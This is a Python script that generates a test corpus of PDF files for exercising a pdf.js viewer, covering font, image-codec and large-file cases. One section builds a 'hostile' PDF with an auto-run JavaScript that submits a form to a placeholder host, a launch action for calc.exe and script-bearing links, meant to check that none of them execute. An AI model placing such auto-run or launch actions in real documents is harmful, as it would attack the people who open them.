"""PDF spike corpus (made-up content only). Usage: python -I gen_corpus.py <pdfjs package dir> <out dir> [big MB]"""
import io
import os
import struct
import sys

from PIL import Image, ImageDraw, ImageFont

PKG, OUT = sys.argv[1], sys.argv[2]
BIG_MB = float(sys.argv[3]) if len(sys.argv) > 3 else 50
os.makedirs(OUT, exist_ok=True)


def pdf(objects, root=1):
    """objects: list of bytes (object bodies, numbered from 1). Streams pass (dict_bytes, data)."""
    out = io.BytesIO()
    out.write(b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n")
    offsets = []
    for i, body in enumerate(objects, start=1):
        offsets.append(out.tell())
        out.write(b"%d 0 obj\n" % i)
        if isinstance(body, tuple):
            d, data = body
            out.write(d.rstrip(b">") + b" /Length %d >>\nstream\n" % len(data) if d.endswith(b">>") else d)
            out.write(data)
            out.write(b"\nendstream")
        else:
            out.write(body)
        out.write(b"\nendobj\n")
    xref = out.tell()
    out.write(b"xref\n0 %d\n0000000000 65535 f \n" % (len(objects) + 1))
    for off in offsets:
        out.write(b"%010d 00000 n \n" % off)
    out.write(b"trailer\n<< /Size %d /Root %d 0 R >>\nstartxref\n%d\n%%%%EOF\n" % (len(objects) + 1, root, xref))
    return out.getvalue()


def write(name, data):
    with open(os.path.join(OUT, name), "wb") as f:
        f.write(data)
    print(name, len(data))


def one_page(content, resources, extra_page=b"", extra_objects=()):
    # 1 catalog, 2 pages, 3 page, 4 content, then extras (numbered from 5)
    objs = [
        b"<< /Type /Catalog /Pages 2 0 R >>",
        b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources " + resources + b" /Contents 4 0 R " + extra_page + b">>",
        (b"<< >>", content),
    ]
    objs.extend(extra_objects)
    return objs


# 1. Text in an embedded TrueType font (LiberationSans, shipped with pdfjs-dist under the SIL OFL).
ttf_path = os.path.join(PKG, "standard_fonts", "LiberationSans-Regular.ttf")
ttf = open(ttf_path, "rb").read()
face = ImageFont.truetype(ttf_path, 1000)
widths = b" ".join(b"%d" % round(face.getlength(chr(c))) for c in range(32, 127))
text = b"BT /F1 28 Tf 72 700 Td (Quarry Yard venue plan) Tj 0 -40 Td /F1 16 Tf (Embedded font check: AaBbCc 0123456789) Tj ET"
write("text-embedded.pdf", pdf(one_page(text, b"<< /Font << /F1 5 0 R >> >>", extra_objects=[
    b"<< /Type /Font /Subtype /TrueType /BaseFont /LiberationSans /FirstChar 32 /LastChar 126 /Widths [" + widths + b"] /Encoding /WinAnsiEncoding /FontDescriptor 6 0 R >>",
    b"<< /Type /FontDescriptor /FontName /LiberationSans /Flags 32 /FontBBox [-200 -300 1200 1000] /ItalicAngle 0 /Ascent 905 /Descent -212 /CapHeight 716 /StemV 80 /FontFile2 7 0 R >>",
    (b"<< /Length1 %d >>" % len(ttf), ttf),
])))

# 2. Text in a standard font that is not embedded: pdf.js asks for its standard font data.
text2 = b"BT /F1 28 Tf 72 700 Td (Harbor and Pine standard font) Tj 0 -40 Td /F1 16 Tf (Helvetica, not embedded) Tj ET"
write("text-standard.pdf", pdf(one_page(text2, b"<< /Font << /F1 5 0 R >> >>", extra_objects=[
    b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>",
])))


def image_page(name, image_dict, data, w=400, h=300):
    content = b"q %d 0 0 %d 106 300 cm /Im1 Do Q BT /F1 14 Tf 72 720 Td (%s) Tj ET" % (w, h, name.encode())
    return pdf(one_page(content, b"<< /XObject << /Im1 5 0 R >> /Font << /F1 6 0 R >> >>", extra_objects=[
        (image_dict, data),
        b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
    ]))


# 3. A JPEG 2000 image (JPXDecode): decoded by OpenJPEG (WASM in pdf.js 6.5.438).
grad = Image.new("RGB", (400, 300))
px = grad.load()
for y in range(300):
    for x in range(400):
        px[x, y] = (int(20 + 200 * x / 400), int(160 - 100 * y / 300), 90 if 120 < y < 180 else 200)
buf = io.BytesIO()
grad.save(buf, "JPEG2000", irreversible=False)
write("jpx.pdf", image_page("JPX image", b"<< /Type /XObject /Subtype /Image /Width 400 /Height 300 /Filter /JPXDecode >>", buf.getvalue()))

# 4. A CCITT G4 image (CCITTFaxDecode): pdf.js 6.5.438 decodes it with the JBIG2/CCITT WASM module.
W, H = 800, 400
bw = Image.new("1", (W, H), 1)
d = ImageDraw.Draw(bw)
d.rectangle([40, 40, 360, 200], fill=0)
d.ellipse([420, 60, 760, 360], fill=0)
d.rectangle([40, 260, 380, 360], fill=0)
tb = io.BytesIO()
bw.save(tb, "TIFF", compression="group4", tiffinfo={278: H})
tb.seek(0)
t = Image.open(tb)
assert len(t.tag_v2[273]) == 1, t.tag_v2[273]
offset = t.tag_v2[273][0]  # the libtiff tile offset is 0, so read StripOffsets
counts = t.tag_v2[279]
g4 = tb.getvalue()[offset:offset + counts[0]]
photometric = t.tag_v2.get(262)
print("tiff photometric", photometric, "g4 bytes", len(g4))
black_is_1 = b"true" if photometric == 1 else b"false"
write("ccitt.pdf", image_page("CCITT G4 image", b"<< /Type /XObject /Subtype /Image /Width %d /Height %d /ColorSpace /DeviceGray /BitsPerComponent 1 /Filter /CCITTFaxDecode /DecodeParms << /K -1 /Columns %d /Rows %d /BlackIs1 %s >> >>" % (W, H, W, H, black_is_1), g4, 400, 200))

# 5. A JBIG2 image: one immediate lossless generic region coded with MMR (the same T.6 bitmap).
def seg(number, kind, data, page=1):
    return struct.pack(">IBBBI", number, kind, 0, page, len(data)) + data

page_info = struct.pack(">IIIIBH", W, H, 0, 0, 0, 0)
region = struct.pack(">IIIIB", W, H, 0, 0, 0) + bytes([0x01]) + g4
jbig2 = seg(0, 48, page_info) + seg(1, 39, region) + seg(2, 49, b"")
write("jbig2.pdf", image_page("JBIG2 image", b"<< /Type /XObject /Subtype /Image /Width %d /Height %d /ColorSpace /DeviceGray /BitsPerComponent 1 /Filter /JBIG2Decode >>" % (W, H), jbig2, 400, 200))

# 6. Hostile: JavaScript on open, a web link, a launch action and a JavaScript link. None may run or navigate.
hostile_text = b"BT /F1 20 Tf 72 700 Td (Hostile sample: script, link and launch) Tj 0 -40 Td (Click here) Tj ET"
objs = one_page(hostile_text, b"<< /Font << /F1 5 0 R >> >>", extra_page=b"/Annots [6 0 R 7 0 R 8 0 R] ", extra_objects=[
    b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
    b"<< /Type /Annot /Subtype /Link /Rect [72 650 300 680] /Border [0 0 0] /A << /S /URI /URI (https://example.invalid/collect) >> >>",
    b"<< /Type /Annot /Subtype /Link /Rect [72 600 300 630] /Border [0 0 0] /A << /S /Launch /F (calc.exe) >> >>",
    b"<< /Type /Annot /Subtype /Link /Rect [72 550 300 580] /Border [0 0 0] /A << /S /JavaScript /JS (app.alert('link script ran')) >> >>",
])
objs[0] = b"<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /JavaScript /JS (app.alert('open script ran'); this.submitForm('https://example.invalid/form')) >> /Names << /JavaScript << /Names [(boot) << /S /JavaScript /JS (app.alert('name script ran')) >>] >> >> >>"
write("hostile.pdf", pdf(objs))

# 8. Image-heavy: one page of 24 distinct JPEG photos (gradient plus light noise), 4 by 6.
photo_objs = [
    b"<< /Type /Catalog /Pages 2 0 R >>",
    b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
    None,
    None,
]
names = []
draws = []
for i in range(24):
    base = Image.linear_gradient("L").resize((900, 600))
    tint = Image.merge("RGB", [base.point(lambda v, k=k: (v * (k + 1) + i * 37) % 256) for k in range(3)])
    grain = Image.merge("RGB", [Image.effect_noise((900, 600), 20) for _ in range(3)])
    photo = Image.blend(tint, grain, 0.25)
    pb = io.BytesIO()
    photo.save(pb, "JPEG", quality=85)
    names.append(b"/P%d %d 0 R" % (i, 5 + i))
    col, row = i % 4, i // 4
    draws.append(b"q 135 0 0 90 %d %d cm /P%d Do Q" % (36 + col * 140, 680 - row * 110, i))
    photo_objs.append((b"<< /Type /XObject /Subtype /Image /Width 900 /Height 600 /ColorSpace /DeviceRGB /BitsPerComponent 8 /Filter /DCTDecode >>", pb.getvalue()))
photo_objs[2] = b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /XObject << " + b" ".join(names) + b" >> >> /Contents 4 0 R >>"
photo_objs[3] = (b"<< >>", b"\n".join(draws))
write("photos.pdf", pdf(photo_objs))

# 7. Big: about BIG_MB of noise JPEG pages, for memory and first-page time.
target = int(BIG_MB * 1024 * 1024)
noise = Image.merge("RGB", [Image.effect_noise((2400, 1800), 90) for _ in range(3)])
jb = io.BytesIO()
noise.save(jb, "JPEG", quality=95)
jpeg = jb.getvalue()
pages = max(1, target // len(jpeg))
kids = b" ".join(b"%d 0 R" % (3 + i * 3) for i in range(pages))
objs = [b"<< /Type /Catalog /Pages 2 0 R >>", b"<< /Type /Pages /Kids [" + kids + b"] /Count %d >>" % pages]
for i in range(pages):
    n = 3 + i * 3
    objs.append(b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /XObject << /Im1 %d 0 R >> >> /Contents %d 0 R >>" % (n + 2, n + 1))
    objs.append((b"<< >>", b"q 540 0 0 405 36 300 cm /Im1 Do Q"))
    objs.append((b"<< /Type /XObject /Subtype /Image /Width 2400 /Height 1800 /ColorSpace /DeviceRGB /BitsPerComponent 8 /Filter /DCTDecode >>", jpeg))
write("big.pdf", pdf(objs))
